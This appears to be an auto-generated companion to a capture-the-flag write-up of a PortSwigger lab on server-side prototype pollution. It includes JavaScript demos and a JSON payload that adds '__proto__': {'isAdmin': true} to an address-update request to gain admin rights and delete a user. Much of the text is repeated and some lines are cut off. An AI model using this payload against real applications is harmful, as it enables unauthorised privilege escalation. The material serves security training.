# Privilege escalation via server-side prototype pollution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C0E99E601E6203E9`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Prototype-Pollution/Prototype-6/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Prototype-Pollution/Prototype-6/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `prototype_pollution`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Privilege escalation via server-side prototype pollution! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Privilege escalation via server-side prototype pollution! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Privilege escalation via server-side prototype pollution and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype
- 1. Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype` (command 2)
- 1. Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype` (command 3)
- 3. Access the admin panel and delete the user `carlos

## Tools

burpsuite

## Phases

### exploitation: 1. Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype`

Home page: Login as user wiener: In the "My account" page, we can update our billing and delivery address. Let's click on the "Submit" button and capture the request in Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /my-account/change-address, with parameter address_line_1, address_line_2, city, postcode, country, sessionId in JSON format. If the action has no error, it'll response a JSON data: What's interesting for us is the isAdmin key. Now, what if

Documented artifact:
{
    "username":"wiener",
    "firstname":"Peter",
    "lastname":"Wiener",
    "address_line_1":"Wiener HQ",
    "address_line_2":"One Wiener Way",
    "city":"Wienerville",
    "postcode":"BU1 1RP",
    "country":"UK",
    "isAdmin":false
}

**Expected:** returned properties in a response, this can provide a simple way to probe for server-side prototype pollution.

### exploitation: 1. Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype` (command 2)

Home page: Login as user wiener: In the "My account" page, we can update our billing and delivery address. Let's click on the "Submit" button and capture the request in Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /my-account/change-address, with parameter address_line_1, address_line_2, city, postcode, country, sessionId in JSON format. If the action has no error, it'll response a JSON data: What's interesting for us is the isAdmin key. Now, what if

```js
const myObject = { a: 1, b: 2 }; 

// pollute the prototype with an arbitrary property
Object.prototype.foo = 'bar';

// confirm myObject doesn't have its own foo property
myObject.hasOwnProperty('foo'); // false

// list names of properties of myObject
for(const propertyKey in myObject){
    console.log(propertyKey);
}

// Output: a, b, foo
```

**Expected:** returned properties in a response, this can provide a simple way to probe for server-side prototype pollution.

### exploitation: 1. Find a prototype pollution source that you can use to add arbitrary properties to the global `Object.prototype` (command 3)

Home page: Login as user wiener: In the "My account" page, we can update our billing and delivery address. Let's click on the "Submit" button and capture the request in Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /my-account/change-address, with parameter address_line_1, address_line_2, city, postcode, country, sessionId in JSON format. If the action has no error, it'll response a JSON data: What's interesting for us is the isAdmin key. Now, what if

```js
const myArray = ['a','b'];
Object.prototype.foo = 'bar';

for(const arrayKey in myArray){
    console.log(arrayKey);
} 

// Output: 0, 1, foo
```

**Expected:** returned properties in a response, this can provide a simple way to probe for server-side prototype pollution.

### analysis: 3. Access the admin panel and delete the user `carlos`

To do so, we can our inject isAdmin property in /my-account/change-address:* Nice! We now can access to the admin panel! Let's delete user carlos:

Documented artifact:
{
    "address_line_1":"Wiener HQ",
    "address_line_2":"One Wiener Way",
    "city":"Wienerville",
    "postcode":"BU1 1RP",
    "country":"UK",
    "sessionId":"FrxyDjNVyE7jx17mQ7LQBmPAkFXFcXEC",
    "__proto__": {
        "isAdmin": true
    }
}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Prototype-Pollution/Prototype-6/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Prototype-Pollution/Prototype-6/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
